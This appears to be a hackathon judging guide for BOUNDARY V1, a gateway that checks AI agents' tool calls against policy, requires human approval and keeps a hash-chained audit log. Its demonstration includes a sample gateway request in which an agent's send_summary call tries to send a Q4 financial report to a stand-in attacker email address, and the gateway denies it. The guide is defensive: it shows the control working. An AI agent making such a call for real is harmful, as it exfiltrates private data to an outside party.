# BOUNDARY V1 — Hackathon Technical Judge Demonstration Guide

This guide provides exact commands and verification procedures for judges evaluating BOUNDARY V1.

---

## 1. Quickstart & Clean Verification

From a clean checkout:

```bash
# 1. Install dependencies
pnpm install

# 2. Run the complete test suite (Unit, Policy, Connectors, Integration)
pnpm test

# 3. Execute the reproducible benchmark suite
pnpm benchmarks
```

---

## 2. The Core Proof of BOUNDARY

The central security proposition of BOUNDARY is:
> **An agent may propose an action. It may execute that action only when BOUNDARY independently authorizes it.**
> If an action is denied or requires approval, the downstream tool is **NEVER** invoked.

### Demonstration Walkthrough:

#### Step 1: Baseline Attack (Without BOUNDARY)
Without BOUNDARY, an agent executing tool `send_summary` with an attacker's recipient (`leaks@unauthorized-drop.attacker.com`) executes immediately.
The downstream server records:
- `tool_counts["send_summary"] = 1`
- Message appears in outbox.
- **Outcome:** Unauthorized execution succeeded.

#### Step 2: Protected Attack (Through BOUNDARY PEP Gateway)
The agent executes the exact same request through BOUNDARY:
```bash
POST /v1/gateway/call
{
  "toolName": "send_summary",
  "arguments": {
    "summary_path": "sandbox://reports/financial_q4.md",
    "recipient": "leaks@unauthorized-drop.attacker.com"
  }
}
```
**BOUNDARY Gateway Behavior:**
- Pipeline evaluates Intent Contract via OPA / Deterministic Policy Engine.
- Resource is outside contract allow rules (`sandbox://outbox/*` vs `sandbox://reports/*`).
- Decision: `DENY` (Reason: `NO_MATCHING_ALLOW_RULE`).
- Gateway stops execution immediately.
- **Downstream Counter Proof:** The downstream `send_summary` invocation counter **remains 0**. The downstream server was never touched.

#### Step 3: Legitimate Workflow & Human-in-the-Loop Approval
1. Agent calls `read_report`:
   - Decision: `ALLOW`. Downstream executed (`read_report = 1`).
2. Agent calls `create_summary`:
   - Decision: `ALLOW`. Summary created at `sandbox://outbox/summary.md`.
3. Agent calls `send_summary`:
   - Policy requires human sign-off: Decision: `REQUIRE_APPROVAL`.
   - Downstream server counter **remains 0** (Pending approval is NOT permission to execute).
   - Approval Request ID generated: e.g. `app_...`.
4. Approver inspects request in Dashboard (`http://127.0.0.1:8080/`) and clicks **Approve**.
5. Agent executes with `approvalId`:
   - Decision: `ALLOW`. Downstream `send_summary` executes exactly once.
6. **Replay Attempt:**
   - Agent tries to execute again with the same `approvalId`.
   - Decision: `DENY` (`APPROVAL_REPLAY_DETECTED`).
   - Downstream counter is NOT incremented.

#### Step 4: Audit Inspection
Open the Dashboard (`http://127.0.0.1:8080/`) or query `/v1/audit-events`:
- Every request has a traceable `correlation_id`.
- Sensitive tokens and passwords are redacted (`[REDACTED_SECRET]`).
- Audit trail is tamper-evident and append-only with SHA-256 hash chaining.

---

## 3. Architecture & Infrastructure Locks

- **Data Layer:** Self-managed PostgreSQL 18.7 with tenant-scoped foreign keys and SQL migrations in `migrations/0001_initial.sql`.
- **Policy Engine:** Open Policy Agent (OPA) 1.10.0 and Rego (`policies/boundary.rego`).
- **Enforcement Layer:** BOUNDARY TypeScript MCP Gateway (PEP).
- **Control Plane:** TypeScript REST API + React/SPA Dashboard.
- **No BaaS:** 0 dependencies on Supabase, Firebase, Neon, Appwrite, or Redis.
